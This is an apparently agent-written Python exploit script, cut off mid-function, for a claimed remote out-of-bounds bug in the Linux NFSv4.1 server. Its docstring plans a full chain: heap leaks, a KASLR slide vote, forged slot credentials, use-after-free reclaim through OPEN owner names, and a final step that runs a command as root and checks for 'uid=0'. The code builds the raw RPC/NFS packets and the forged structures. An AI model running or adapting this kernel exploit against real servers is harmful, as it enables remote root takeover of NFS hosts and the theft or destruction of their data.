#!/usr/bin/env python3
"""remote_final_corrected.py -- CVE-2026-99362 (nfsd NFSv4.1 slot OOB),
remote-only chain, CORRECTED design.  Supersedes remote_chain.py, which is
left untouched (as are chain_fable.py, chain_leak.py, chain2.py, SPEC2.md).

NOTE ON THE FILE NAME: experiments/remote_final.py is owned by a concurrently
running instrument (oracle-free live hunt, no --selftest/--params).  To avoid
clobbering another agent's work this file is named remote_final_corrected.py;
copy it over remote_final.py when that run is done.

Target 5.10.0-46-cloud-amd64 (Debian 5.10.262-1), lab in lab/README.md.
Interface: NFSv4.1 over TCP/2049.  No /proc/kcore, no SSH, no local file and
no hard-coded runtime address: the only address sources are leaked heap
windows (window-base vote) and the KASLR slide voted from those windows.

  P0 bootstrap  EXCHANGE_ID, carrier CREATE_SESSION(maxresp_cached=100,
                maxreqs=4), RECLAIM_COMPLETE, export file handles, grace poll.
  P1 map        victim V = CREATE_SESSION(maxreqs=42); prime 42 slots with
                cachethis=0 (no OOB copy) under V's own identity; discover the
                slot permutation (mark -> 10067/10076 lattice).
  P2 anchor     arm a MID-PAGE slot, replay it, vote the window base with
                >= 2 agreeing votes, calibrate every slot's page offset.
  P3 arm        arm the slot at ARM_OFF through its predecessor and verify the
                armed record FROM THE BLOB before the replay that trusts it.
  P4 target     pre-groom, re-leak, classify the watched page, require >= 3
                consecutive live group_infos of the victim -> A/S/T.
  P5 slide      pass-1-only slide vote; abort before any free when it fails.
  P6 land       kfree(A) through a vehicle, then hand A to exactly one
                nfsd4_conn (fresh socket per attempt, or CREATE_SESSION(1)
                repeatedly on one socket, then prune to a singleton).
  P7 reclaim    free T,S through their OWN owner slot (preferred) and A through
                the cr_principal forge; refill with layout_A/S/T OPEN owner
                names; a re-leak drives the repair state machine.
  P8 trigger    assert the 19-field preflight from the blob, close(X) only,
                read the proof over NFS, print PASS/FAIL.

CORRECTIONS APPLIED (each measured or disassembly-proven; see the audit)
------------------------------------------------------------------------
1. ARM GEOMETRY.  The slot at page offset 0xF60 is NOT armed: the replay
   window then starts at 0xFA7, and the 64 B of slab padding + the page end
   leave *no* slot record visible, so vote V1 (a visible record's
   cr_group_info paired with the same group_info visible in the window) has no
   source and win_base is underivable.  A mid-page slot is armed instead,
   through its predecessor:

       ARM_OFF  writer  records above  next page at blob+  next page  slot page
       0x6C0    0x660   23             0x8F9 (=2297)        1799 B     2297 B
       0xDE0    0xD80    4             0x1D9 (=473)         3623 B      473 B
       0xF60    0xF00    0            --                    REJECTED (no record)

   (The "2297..3623" span of the audit is these two numbers: at 0x6c0 the next
   page starts at blob+0x8F9 == 2297, at 0xde0 the next page contributes 3623
   visible bytes.)

   0xF60 is additionally rejected by ARM_MAX_OFF (0xEA0).  ARM_OFF is a
   parameter, the predecessor is derived (off-0x60), and the geometry is
   measured from the blob: records above the anchor imply succ_off = 0xF60 -
   0x60*J, cross-checked against the voted window base.

2. UNIQUE IDENTITY.  uid_base/gid_base are unique per victim (uid_base =
   5000 + 100*i, gid_base = 100 + 0x10000*i); slot i gets gids
   [gid_base+14i, +14).  The base vote needs >= 2 agreeing (record, chunk)
   pairings AND 2 distinct records, and any two sessions whose group_info sets
   could be confused are refused (assert_unique_identities; decode_any raises
   on a chunk matching two identities).  Without this a leaked group_info is
   not attributable to (session, slot index), which correction 5 needs.

3. SLIDE.  Only pass 1, window [0xffffffff80000000, 0xffffffffc0000000),
   min_hits >= 10, best >= 4*second, plus the kobject shape confirmation when
   available (confirm="auto").  The default two-pass scan is never used: its
   second window lets module pointers false-accept (measured 1.9%; reproduced
   in --selftest where a blob of module-range words votes 0x3e000000 under the
   two-pass scan and nothing under pass 1).

4. ARM STORE FORM.  `--arm-mode one` sends ONE tag carrying both tag[0]=0xFA
   and the corrupt_tag fields; `two` sends corrupt_tag(4096) then short_tag
   (what the disassembly-pinned reply model requires); `auto` sends one and
   falls back to two.  Either way the successor is verified before any replay:
   sl_status must read as nfserr_replay_cache (bytes 00 00 2a fa at Succ+4),
   otherwise the replay takes the STORE path and free_svc_cred() ->
   put_group_info(GROUP_INFO) faults (measured: nfsd4_sequence_done+0xb4 #PF).
   The check is model-based (predict_slot) and, whenever a lower window
   exists, confirmed from the blob (verify_arm_from_blob).

5. FREE S/T THROUGH THEIR OWN SLOT (preferred).  A store (SEQUENCE,
   cachethis=0, seqid = sl_seqid+1) makes nfsd4_store_cache_entry() call
   free_svc_cred(&slot->sl_cred) -> put_group_info(gi) -> usage 1->0 ->
   groups_free(): exactly one free of exactly that chunk and no OOB copy
   (cachethis=0 skips read_bytes_from_xdr_buf(), nfs4state.c:3137-3162).
   The cr_principal forge stays for A (a conn has no owner slot) and as the
   fallback.  Guards kept: double free (self.freed) and ours_live-only (the
   last leak must show the chunk as a live group_info of ours, usage 1).

6. CONN LANDING, both forms.  (a) a fresh socket per attempt (proven, 1..62
   sockets); (b) CREATE_SESSION(maxreqs=1) repeatedly on ONE open socket with
   a re-leak after each, then DESTROY the extra sessions of that transport so
   xpt_users is singleton again before adoption.  Both honour the temp-conn
   cap (threads+3)*20 and close failed sockets.

7. LEASE.  The armed window is renewed by REPLAY (SEQUENCE with the armed
   slot's seqid, cachethis=1, AUTH_NULL) every <= 60 s -- never by a store (a
   store on the armed slot is the #PF path).  The main loop calls
   gate_budget() before every irreversible step; abandoning disarms
   (gi=0, uid 0xFFFFFFFE) and parks fd X instead of closing it.

KEPT from remote_chain.py: the parser/classifier lattice (slot records,
PageView, kind()), the reclaim state machine with positions (repair_actions),
the abort-to-park discipline, the proof read-back, the 19-field preflight.

  python3 remote_final_corrected.py --selftest [--verbose]
  python3 remote_final_corrected.py --dry-run [BLOB] [--arm-off 0x6c0] [--base ADDR]
  python3 remote_final_corrected.py --params | --plan [--scenario gi-groom]
  python3 remote_final_corrected.py HOST [PORT] [--no-trigger] [--json out.json]
"""

import argparse
import json
import os
import socket
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)
import chain2 as C2                      # noqa: E402  (SPEC2.md scaffold)
import slide2 as S2                      # noqa: E402  (KASLR slide vote)

# measured constants -----------------------------------------------------------
MARK_L, MARK_COPY = 21, 68          # aimed_inst1_facts.log:5-6 (L=21 -> 10067)
MARKSEQ = C2.MARKSEQ                # 0x00532700: the seqid a 10067 store leaves
ARM_DATALEN = 4096                  # sl_datalen the arm forges (window size)
ARM_COPY = 100                      # reply bytes a 64-byte tag copies (regime 3)
SHORT_L, SHORT_TAG0 = 42, 0xFA      # 42 -> 0x2a in be32(taglen); tag[0]=0xfa
REPLAY_STATUS = 0xFA2A0000          # LE u32 of the bytes 00 00 2a fa at Succ+4
TAG_IN_COPY, STATUS_IN_COPY = 0x20, 0x18     # tag[0] -> copy[0x20] == Succ+7
SLOT_STRIDE, SLOTS_PER_PAGE = 0x60, 42
SLOT_PAGE_USED = SLOTS_PER_PAGE * SLOT_STRIDE        # 0xFC0, 64 B padding after
SLOT_TOP_OFF = 0xF60                # last slot of a kmalloc-96 page
ARM_MAX_OFF = 0xEA0                 # anchors above this hide too much of page+1
NEXT_PAGE_LEN = 0x1000              # a window is 4096 B (lab/README.md:193-203)
C64 = 0x40                          # kmalloc-64 stride == sizeof(nfsd4_conn)
XPT_USERS_OFF, SE_CONNS_OFF = C2.XPT_USERS_OFF, C2.SE_CONNS_OFF
GROUP_INFO = C2.GROUP_INFO
MAXRESP_CACHED, MAXREQS, MAXOPS = 100, 42, 16
NGIDS = C2.NGIDS                    # 14 -> 8 + 14*4 = 64 B group_info
IDENT_UID0, IDENT_GID0 = C2.UID0, C2.GID0        # 5000 / 100
IDENT_UID_STRIDE, IDENT_GID_STRIDE = 100, 0x10000
UID_VEH = 2000                      # vehicle slots: 0 gids -> kmalloc-8
EXPORT, PROOF = (b"srv", b"nfs", b"shared"), b"r"
CMD = b"id>/srv/nfs/shared/r"       # 20 B, fits the layout_T string area
MARKER = b"uid=0"                   # what the proof file must contain
OP_PUTROOTFH, OP_LOOKUP, OP_GETFH, OP_PUTFH = 24, 15, 10, 22
OP_OPEN, OP_READ, OP_DESTROY, OP_SEQUENCE = 18, 25, 44, 53
OP_EXCHANGE_ID, OP_CREATE_SESSION, OP_RECLAIM_COMPLETE = 42, 43, 58
OP_BIND_CONN = 41
AUTH_NULL, AUTH_UNIX = 0, 1
E_OK, E_GRACE = 0, 10013
E_MISORDERED, E_REP_TOO_BIG_TO_CACHE = C2.E_MISORDERED, 10067
E_CONN_NOT_BOUND = 10067            # marker_atlas: 10067 is REP_TOO_BIG_TO_CACHE
E_FALSE_RETRY, E_REPLAY_CACHE = C2.E_FALSE_RETRY, 11002
NFSD4_MAX_TAGLEN = 128              # nfs4xdr.c: a longer compound tag is EINVAL

# arm geometry table: ARM_OFF -> predecessor (the writer that owns it)
ARM_TABLE = {0x6C0: 0x660, 0xDE0: 0xD80, 0xEA0: 0xE40, 0xF00: 0xEA0, 0xF60: 0xF00}
ARM_OFF_DEF = 0x6C0                 # measured: watch_agent_b2.log v05 (armed
ARM_OFF_ALT = 0xDE0                 # slot 0x6c0 kcore MATCH, chain -> root)


# byte / wire helpers ----------------------------------------------------------
def p32(x):
    return struct.pack(">I", x & 0xFFFFFFFF)


def p64(x):
    return struct.pack(">Q", x & 0xFFFFFFFFFFFFFFFF)


def opaque(b):
    return p32(len(b)) + b + b"\x00" * C2.pad4(len(b))


d32, q64 = C2.d32, C2.q64


def cred_null():
    return p32(AUTH_NULL) + p32(0)


def cred_unix(uid, gid, gids=(), host=b"nfs2root"):
    """AUTH_UNIX; 14 gids -> a 64-byte group_info (the bait), 0 gids -> the
    8-byte groups_alloc(0) object, i.e. no kmalloc-64 noise."""
    body = (p32(0) + opaque(host) + p32(uid) + p32(gid) + p32(len(gids))
            + b"".join(p32(g) for g in gids))
    return p32(AUTH_UNIX) + p32(len(body)) + body


def rpc_msg(xid, body, cred):
    return (p32(xid) + p32(0) + p32(2) + p32(100003) + p32(4) + p32(1) + cred
            + p32(0) + p32(0) + body)


def chan_attrs(cached, maxreqs, maxops=MAXOPS):
    return (p32(0) + p32(1048576) + p32(1048576) + p32(cached) + p32(maxops)
            + p32(maxreqs) + p32(0))


def build_create_session(clid, seq, cached, maxreqs):
    """Fore channel only; the back channel asks for the protocol minimum so nfsd
    never creates a back-channel transport."""
    return (p32(OP_CREATE_SESSION) + p64(clid) + p32(seq) + p32(0)
            + chan_attrs(cached, maxreqs) + chan_attrs(0, 1) + p32(0)
            + p32(1) + p32(0))


def op_sequence(sid, seqid, cachethis, slot):
    return p32(OP_SEQUENCE) + sid + p32(seqid) + p32(slot) + p32(0) + p32(cachethis)


def op_open(clid, owner):
    """OPEN(CLAIM_FH|NOCREATE): the 64-byte owner name is the kmalloc-64
    allocation (kmemdup in alloc_stateowner) that refills a freed chunk."""
    return (p32(OP_OPEN) + p32(0) + p32(1) + p32(0) + p64(clid) + opaque(owner)
            + p32(0) + p32(4))


def op_read(stateid=b"\x00" * 16, off=0, count=4096):
    return p32(OP_READ) + stateid + p64(off) + p32(count)


def compound(tag, ops):
    return opaque(tag) + p32(1) + p32(len(ops)) + b"".join(ops)


def walk(r):
    """COMPOUND4res -> (status, [(opnum, op_status, result_offset)])."""
    if not r or len(r) < 12:
        return None, []
    off, tl = 4, d32(r, 4)
    off += 4 + tl + C2.pad4(tl)
    n, off = d32(r, off), off + 4
    ops = []
    for _ in range(n):
        if off + 8 > len(r):
            break
        opn, ost = d32(r, off), d32(r, off + 4)
        off += 8
        ops.append((opn, ost, off))
        if ost:
            break
        if opn == OP_SEQUENCE:
            off += 36
        elif opn == OP_GETFH:
            ln = d32(r, off)
            off += 4 + ln + C2.pad4(ln)
        elif opn == OP_READ:
            ln = d32(r, off + 4)
            off += 8 + ln + C2.pad4(ln)
        elif opn == OP_CREATE_SESSION:
            off += 16 + 8 + 56
        elif opn not in (OP_PUTROOTFH, OP_PUTFH, OP_LOOKUP, OP_DESTROY, OP_OPEN):
            break
    return d32(r, 0), ops


class Abort(Exception):
    """A gate failed; the caller disarms and leaves the armed session alone."""


def need(cond, fmt, *a):
    """Gate helper: raise chain2.Refuse when a precondition is missing."""
    if not cond:
        raise C2.Refuse(fmt % a if a else fmt)
    return True


# ---------------------------------------------------------------------------
# geometry: the arm's page offset, its predecessor, what the window shows
# ---------------------------------------------------------------------------
def slot_page_off_ok(off):
    return isinstance(off, int) and off % SLOT_STRIDE == 0 and 0 <= off <= SLOT_TOP_OFF


def window_mod(succ_off):
    """win_base & 0xFFF for a window whose armed slot sits at `succ_off`."""
    return (succ_off + C2.SL_DATA) & 0xFFF


def next_page_off(succ_off):
    """Blob offset of the first byte of the physical page after the slot page
    (the window is [succ+0x47, succ+0x47+4096))."""
    return NEXT_PAGE_LEN - window_mod(succ_off)


def next_page_bytes(succ_off):
    return NEXT_PAGE_LEN - next_page_off(succ_off)


def slots_above(off):
    """Slot records visible above an anchor at `off` (0x60 grid up to 0xF60)."""
    return (SLOT_TOP_OFF - off) // SLOT_STRIDE


def pred_of(off):
    """The writer whose OOB copy lands on the slot at `off` (Succ(w) = w+0x60)."""
    return None if off is None or off < SLOT_STRIDE else off - SLOT_STRIDE


def arm_ok(off, max_off=ARM_MAX_OFF):
    """CORRECTION 1: mid-page, with slot records above it and enough of the
    next page still visible."""
    return (slot_page_off_ok(off) and off <= max_off and slots_above(off) >= 1
            and next_page_bytes(off) >= 3 * C64)


def succ_off_from_records(n_records, top=SLOT_TOP_OFF):
    """The armed slot's page offset, implied by the records visible above it."""
    return top - SLOT_STRIDE * n_records


def geometry_of(n_records):
    off = succ_off_from_records(n_records)
    if off < 0:
        return dict(n=n_records, succ_off=off, window_off=None,
                    next_page_off=None, next_page_bytes=0, tail=False,
                    arm_ok=False)
    return dict(n=n_records, succ_off=off, window_off=window_mod(off),
                next_page_off=next_page_off(off),
                next_page_bytes=next_page_bytes(off),
                tail=(off == SLOT_TOP_OFF), arm_ok=arm_ok(off))


def geometry_table():
    """The CORRECTION 1 table, for --params and the selftest."""
    out = []
    for off in sorted(ARM_TABLE):
        if off > SLOT_TOP_OFF:
            continue
        out.append(dict(arm_off=off, pred=pred_of(off),
                        records=slots_above(off),
                        next_page_off=next_page_off(off),
                        next_page_bytes=next_page_bytes(off),
                        arm_ok=arm_ok(off)))
    return out


# ---------------------------------------------------------------------------
# identity: uid_base / gid_base unique per victim (CORRECTION 2)
# ---------------------------------------------------------------------------
class Ident:
    """One session's victim identity.  Slot i is primed with uid_base+i and the
    group_info gids [gid_base + NGIDS*i, +NGIDS): the gid index names the slot,
    and the ranges of two Idents must not overlap."""

    __slots__ = ("tag", "uid_base", "gid_base", "ngids", "nslots")

    def __init__(self, tag, uid_base, gid_base, ngids=NGIDS, nslots=SLOTS_PER_PAGE):
        self.tag, self.uid_base, self.gid_base = tag, uid_base, gid_base
        self.ngids, self.nslots = ngids, nslots
        need(ngids * nslots <= 0x10000,
             "identity %s: %d gids * %d slots exceeds the 0x10000 gid stride",
             tag, ngids, nslots)
        need(0 <= gid_base and gid_base + ngids * nslots <= 0x7FFFFFFF,
             "identity %s: gid range outside the 31-bit space", tag)
        need(0 <= uid_base and uid_base + nslots <= 0xFFFFFFF0,
             "identity %s: uid range outside the 32-bit space", tag)

    def uid(self, i):
        return self.uid_base + i

    def idx_of_uid(self, uid):
        d = uid - self.uid_base
        return d if 0 <= d < self.nslots else None

    def gid(self, i, k):
        return self.gid_base + self.ngids * i + k

    def gids(self, i):
        return [self.gid(i, k) for k in range(self.ngids)]

    def uid_span(self):
        return (self.uid_base, self.uid_base + self.nslots)

    def gid_span(self):
        return (self.gid_base, self.gid_base + self.ngids * self.nslots)

    def decode(self, chunk):
        """('live'|'free', idx) for a group_info of this identity, else None.
        A freed chunk keeps usage/ngroups and every gid but 6 and 7 (the SLUB
        freepointer at +0x20 covers exactly those two), so the live test is
        exact and the freed test relaxes those two gids."""
        if len(chunk) < 8 + 4 * self.ngids:
            return None
        usage, n = struct.unpack_from("<iI", chunk, 0)
        if n != self.ngids or not 1 <= usage <= 0xFFFF:
            return None
        gid = struct.unpack_from("<%dI" % self.ngids, chunk, 8)
        i = (gid[0] - self.gid_base) // self.ngids
        if 0 <= gid[0] - self.gid_base and 0 <= i < self.nslots:
            if all(gid[k] == self.gid(i, k) for k in range(self.ngids)):
                return "live", i
        i = (gid[0] - self.gid_base) // self.ngids
        if 0 <= i < self.nslots:
            if all(gid[k] == self.gid(i, k) for k in range(self.ngids)
                   if k not in (6, 7)):
                return "free", i
        return None

    def __repr__(self):
        return "<Ident %s uid=%d gid=%d>" % (self.tag, self.uid_base, self.gid_base)


def make_ident(index, tag=None, nslots=SLOTS_PER_PAGE, ngids=NGIDS):
    """Victim `index` gets its own uid *and* gid base: uid_base = 5000+100*i,
    gid_base = 100+0x10000*i (CORRECTION 2)."""
    return Ident(tag if tag is not None else "v%02d" % index,
                 IDENT_UID0 + IDENT_UID_STRIDE * index,
                 IDENT_GID0 + IDENT_GID_STRIDE * index, ngids, nslots)


def spans_overlap(a, b):
    return a[0] < b[1] and b[0] < a[1]


def assert_unique_identities(idents):
    """No two sessions may share or overlap a uid/gid range: otherwise a leaked
    chunk could belong to either, and both the base vote and the own-slot free
    would be ambiguous."""
    seen = list(idents)
    for a in range(len(seen)):
        for b in range(a + 1, len(seen)):
            x, y = seen[a], seen[b]
            need(not spans_overlap(x.uid_span(), y.uid_span()),
                 "identities %s and %s share a uid range", x.tag, y.tag)
            need(not spans_overlap(x.gid_span(), y.gid_span()),
                 "identities %s and %s share a gid range: their group_info "
                 "sets are byte-identical, the vote and the free route become "
                 "ambiguous", x.tag, y.tag)
    return True


def decode_any(chunk, idents):
    """(ident, state, idx) for the identity that matches; raises when two do
    (which assert_unique_identities prevents)."""
    hits = []
    for ident in idents:
        d = ident.decode(chunk)
        if d is not None:
            hits.append((ident, d[0], d[1]))
    if len(hits) > 1:
        raise C2.Refuse("chunk matches %d identities (%s): the group_info sets "
                        "are not unique" % (len(hits), [h[0].tag for h in hits]))
    return hits[0] if hits else None


# ---------------------------------------------------------------------------
# the reply model: what the OOB copy leaves in Succ(w)
# ---------------------------------------------------------------------------
def align4(n):
    return (n + 3) & ~3


def reply_regime(taglen):
    """marker_atlas.reply_regime: 0 clean (nothing cached), 2 truncated body
    (status 10067), 3 truncated header (status 0)."""
    a = align4(taglen)
    p = 36 + a
    if p + 8 + 36 <= MAXRESP_CACHED:
        return 0
    if p + 8 <= MAXRESP_CACHED:
        return 2
    return 3


def reply_len(taglen):
    """Reply bytes nfsd4_store_cache_entry() copies (== the writer's new
    sl_datalen).  Measured: 68 B for L=21, 100 B for L=64."""
    a, r = align4(taglen), reply_regime(taglen)
    return 0 if r == 0 else (44 + a if r == 2 else 36 + a)


def reply_status(taglen):
    r = reply_regime(taglen)
    return 0 if r in (0, 3) else E_REP_TOO_BIG_TO_CACHE


RPC_HDR = 24                        # RPC accepted-reply header before the status


def reply_prefix(taglen, tag):
    """The cached reply prefix: payload[24..28) = be32(compound status),
    payload[28..32) = be32(taglen), payload[32..] = tag, then be32(1) and, for
    a truncated body, the SEQUENCE op header (marker_atlas.reply_prefix)."""
    st, a = reply_status(taglen), align4(taglen)
    p = bytearray(RPC_HDR) + p32(st) + p32(taglen) + tag + bytes(a - len(tag))
    p += p32(1)
    if reply_regime(taglen) == 2:
        p += p32(OP_SEQUENCE) + p32(st)
    return bytes(p)


SUCC_IN_PAYLOAD = 0x19              # payload[25] == Succ+0 (copy at w+0x47)


def succ_copy(taglen, tag, copy_len=None):
    """(successor bytes the copy writes, copy length).  The copy starts at
    writer+0x47 == Succ-0x19, so succ[i] = payload[0x19+i]."""
    n = reply_len(taglen) if copy_len is None else copy_len
    need_len = SUCC_IN_PAYLOAD + SLOT_STRIDE
    pay = reply_prefix(taglen, tag)[:n]
    if len(pay) < need_len:
        pay = pay + bytes(need_len - len(pay))
    k = max(0, min(SLOT_STRIDE, n - SUCC_IN_PAYLOAD))
    return bytes(pay[SUCC_IN_PAYLOAD:SUCC_IN_PAYLOAD + k]), n, k


def parse_slot_bytes(s):
    """The nfsd4_slot fields of a 0x60-byte slot image."""
    return dict(seqid=d32(s, C2.SL_SEQID), status=d32(s, C2.SL_STATUS),
                uid=d32(s, C2.SL_CRED + C2.CR_UID),
                gid=d32(s, C2.SL_CRED + C2.CR_GID),
                gi=q64(s, C2.SL_CRED + C2.CR_GROUP_INFO),
                flavor=d32(s, C2.SL_CRED + C2.CR_FLAVOR),
                principal=q64(s, C2.SL_CRED + C2.CR_PRINCIPAL),
                datalen=d32(s, C2.SL_DATALEN),
                opcnt=struct.unpack_from("<H", s, C2.SL_OPCNT)[0],
                flags=s[C2.SL_FLAGS])


def succ_after(tags):
    """The successor image after a sequence of stores on the same writer (each
    store copies its own reply, so a later store only overwrites the front)."""
    s = bytearray(SLOT_STRIDE)
    for tag in tags:
        v, _n, k = succ_copy(len(tag), tag)
        s[:k] = v[:k]
    return bytes(s)


def predict_plan(plan):
    """Everything a store plan leaves in its successor, from the model alone."""
    tags = [t for _label, t in plan]
    v = parse_slot_bytes(succ_after(tags))
    v.update(taglen=len(tags[-1]), tag0=tags[-1][0] if tags[-1] else None,
             copy_len=reply_len(len(tags[-1])),
             reply_status=reply_status(len(tags[-1])),
             regime=reply_regime(len(tags[-1])), stores=len(tags))
    v["replayable"] = slot_ok_for_replay(v)
    return v


def succ_view(taglen, tag, copy_len=None):
    """Compatibility helper: the successor image of ONE store."""
    v, _n, _k = succ_copy(taglen, tag, copy_len)
    return v + bytes(SLOT_STRIDE - len(v))


def build_arm_one(taglen=ARM_COPY):
    """CORRECTION 4: ONE tag carrying tag[0]=0xFA *and* the corrupt_tag fields.
    The successor's sl_status low bytes come from be32(taglen), so this can
    only be replayable when taglen & 0xFF == 0x2A -- and taglen 42 is regime 2,
    whose 88-byte copy stops 2 bytes short of sl_datalen at Succ+0x40.
    predict_plan() proves that; arm_plan() then falls back.  `--arm-mode one`
    lets the lab measure the real kernel anyway."""
    need(64 <= taglen <= NFSD4_MAX_TAGLEN,
         "one-store tag length %d outside 64..%d", taglen, NFSD4_MAX_TAGLEN)
    t = bytearray(taglen)
    t[0] = SHORT_TAG0
    C2.put32(t, C2.TAG_CRED + C2.CR_UID, 0xFFFFFFFF)
    C2.put32(t, C2.TAG_CRED + C2.CR_GID, 0xFFFFFFFF)
    C2.put64(t, C2.TAG_CRED + C2.CR_GROUP_INFO, GROUP_INFO)
    C2.put32(t, C2.TAG_DATALEN, ARM_DATALEN)
    struct.pack_into("<H", t, C2.TAG_OPCNT, 1)
    t[C2.TAG_FLAGS] = C2.FLAG_ARMED
    return bytes(t)


ARM_PLANS = {
    "one": [("arm_one", build_arm_one)],
    "two": [("arm1", lambda: C2.build_arm(ARM_DATALEN)),
            ("arm2", C2.build_short_tag)],
}


def arm_plan(mode="auto"):
    """The ordered store plan for one arm, with its prediction.

    one : a single 100-byte tag (CORRECTION 4)
    two : corrupt_tag(4096) then short_tag (measured replayable)
    auto: one, then two when one is not replayable (verified, not guessed)
    """
    need(mode in ("auto", "one", "two"), "unknown arm_mode %r", mode)
    one = [(lab, fn()) for lab, fn in ARM_PLANS["one"]]
    two = [(lab, fn()) for lab, fn in ARM_PLANS["two"]]
    if mode == "two":
        plan, fell = two, False
    elif mode == "one":
        plan, fell = one, False
    else:
        p1 = predict_plan(one)
        plan, fell = (one, False) if p1["replayable"] else (one + two, True)
    return dict(mode=mode, plan=plan, pred=predict_plan(plan), fell_back=fell,
                one_pred=predict_plan(one))


def assert_replayable(pred, what="arm"):
    """CORRECTION 4 gate: never replay an arm whose sl_status is not
    nfserr_replay_cache.  The replay would take the STORE path and
    free_svc_cred() -> put_group_info(GROUP_INFO) would fault."""
    need(pred is not None, "%s: no prediction", what)
    need(pred["status"] == REPLAY_STATUS,
         "%s: sl_status would be %#010x, not nfserr_replay_cache (%#010x): the "
         "replay would store and fault", what, pred["status"] or 0, REPLAY_STATUS)
    need(pred["datalen"] == ARM_DATALEN, "%s: sl_datalen would be %s, not %d",
         what, pred["datalen"], ARM_DATALEN)
    need(pred["opcnt"] == 1, "%s: sl_opcnt would be %s", what, pred["opcnt"])
    need(pred["flags"] & 0x0F == C2.FLAG_ARMED, "%s: sl_flags would be %#x",
         what, pred["flags"])
    need(pred["gi"] == GROUP_INFO and pred["uid"] == 0xFFFFFFFF,
         "%s: forged cred would be gi=%#x uid=%#x (same_creds() fails)",
         what, pred["gi"] or 0, pred["uid"] or 0)
    return True


# ---------------------------------------------------------------------------
# store model, window geometry, page records (kept, identity-aware)
# ---------------------------------------------------------------------------
def model_seqid(status):
    """sl_seqid a store leaves in its successor, from the reply status: the copy
    starts at Succ-0x19, be32(compound status) lands at copy[0x18] and
    be32(tag length) at copy[0x1c], so sl_seqid = LE32(status_be[1:4] + 0)."""
    if not isinstance(status, int):
        return None
    b = struct.pack(">I", status & 0xFFFFFFFF)
    return int.from_bytes(bytes([b[1], b[2], b[3], 0]), "little")


def store_payload(tag, status, copy_len):
    """The bytes nfsd copies to writer+0x47 (== Succ-0x19) for a store whose
    reply status is `status`; only the measured anchors are modelled."""
    p = bytearray(copy_len)
    if len(p) >= STATUS_IN_COPY + 8:
        p[STATUS_IN_COPY:STATUS_IN_COPY + 8] = struct.pack(
            ">II", status & 0xFFFFFFFF, len(tag))
        p[TAG_IN_COPY:min(TAG_IN_COPY + len(tag), copy_len)] = \
            tag[:max(0, copy_len - TAG_IN_COPY)]
    return bytes(p)


def apply_store(page, w_off, tag, status, copy_len):
    """Simulate the OOB copy on a 4 KiB slot page (selftest/dry-run only)."""
    start = w_off + 0x47
    pay = store_payload(tag, status, copy_len)
    page[start:start + len(pay)] = pay[:max(0, 0x1000 - start)]
    return start


def slot_records(blob, idents, nslots=SLOTS_PER_PAGE):
    """Slot records visible after the successor, on the measured 0x19+0x60k
    grid.  The run stops at the first non-slot object (page padding, page
    boundary or a slot whose cred was forged), which is what makes len() a
    geometry measurement: the records above the anchor end at 0xF60."""
    if isinstance(idents, Ident):
        idents = [idents]
    out = []
    for j in range(nslots):
        o = 0x19 + SLOT_STRIDE * j
        if o + C2.SLOT_SIZE > len(blob):
            break
        uid = d32(blob, o + C2.SL_CRED + C2.CR_UID)
        gid = d32(blob, o + C2.SL_CRED + C2.CR_GID)
        flavor = d32(blob, o + C2.SL_CRED + C2.CR_FLAVOR)
        gi = q64(blob, o + C2.SL_CRED + C2.CR_GROUP_INFO)
        datalen, flags = d32(blob, o + C2.SL_DATALEN), blob[o + C2.SL_FLAGS]
        if gid != 0 or flavor not in (0, 1) or datalen > 0x2000 or flags & ~0x1F:
            break
        if not (C2.canon(gi) or gi == GROUP_INFO):
            break
        ident, idx = None, None
        for it in idents:
            idx = it.idx_of_uid(uid)
            if idx is not None:
                ident = it
                break
        if ident is None:
            break
        out.append(dict(o=o, idx=idx, ident=ident, gi=gi,
                        seqid=d32(blob, o + C2.SL_SEQID),
                        status=d32(blob, o + C2.SL_STATUS), datalen=datalen,
                        opcnt=struct.unpack_from("<H", blob, o + C2.SL_OPCNT)[0],
                        flags=flags))
    return out


def grid_ok(records, stride=SLOT_STRIDE):
    """Records must sit on one contiguous 0x60 grid (a broken grid means the
    window is not the slot page we think it is)."""
    offs = [r["o"] for r in records]
    return not offs or offs == list(range(offs[0], offs[0] + stride * len(offs), stride))


def geometry(blob, idents, nslots=SLOTS_PER_PAGE):
    """The anchor's page offset, implied by the records visible above it."""
    recs = slot_records(blob, idents, nslots)
    g = geometry_of(len(recs))
    g["records"] = recs
    return g


def assert_window(blob, base, succ_off, idents, what="window"):
    """Gate before any target work: this blob is the window we asked for."""
    geo = geometry(blob, idents)
    need(grid_ok(geo["records"]), "%s: slot grid broken", what)
    need(geo["succ_off"] == succ_off,
         "%s: %d visible record(s) imply succ_off %#x, armed %#x",
         what, len(geo["records"]), geo["succ_off"], succ_off)
    need(arm_ok(succ_off), "%s: succ_off %#x is not a usable mid-page anchor",
         what, succ_off)
    if base is not None:
        need((base & 0xFFF) == window_mod(succ_off),
             "%s: window base %#x disagrees with succ_off %#x",
             what, base, succ_off)
    return geo


class PageView:
    """The 4 KiB physical page that follows the slot page, seen through the
    leak; every chunk address is page_base + 0x40*k."""

    def __init__(self, blob, page_off, page_base=None, idents=()):
        self.page_off, self.page_base = page_off, page_base
        self.idents = [idents] if isinstance(idents, Ident) else list(idents)
        self.raw = bytes(blob[page_off:page_off + NEXT_PAGE_LEN])

    def __len__(self):
        return len(self.raw)

    def chunk(self, k):
        o = C64 * k
        return None if k < 0 or o + C64 > len(self.raw) else self.raw[o:o + C64]

    def addr(self, k):
        return None if self.page_base is None else self.page_base + C64 * k

    def index_of(self, addr):
        """Chunk index of an absolute address (None when off the page/grid)."""
        if self.page_base is None or addr is None:
            return None
        d = addr - self.page_base
        return d // C64 if d >= 0 and d % C64 == 0 else None

    def gi(self, k):
        """('live'|'freed', ident, index) when chunk k is one of our 14-gid
        group_infos; a freed one keeps every gid but 6 and 7 (freepointer)."""
        c = self.chunk(k)
        if c is None or not self.idents:
            return None, None, None
        d = decode_any(c, self.idents)
        if d is None:
            return None, None, None
        ident, state, idx = d
        if state == "live":
            return "live", ident, idx
        fp = q64(c, 0x20)
        return ("freed", ident, idx) if fp is not None and not (
            C2.HLO <= fp < C2.HHI) else (None, None, None)

    def kind(self, k):
        """'group_info' | 'freed' | 'conn' | 'zero' | 'foreign' | 'absent'."""
        c = self.chunk(k)
        if c is None:
            return "absent"
        st, _i, _x = self.gi(k)
        if st is not None:
            return "group_info" if st == "live" else "freed"
        if C2.is_conn(c, 0) is not None:
            return "conn"
        return "zero" if c == bytes(C64) else "foreign"

    def conn(self, k):
        c = self.chunk(k)
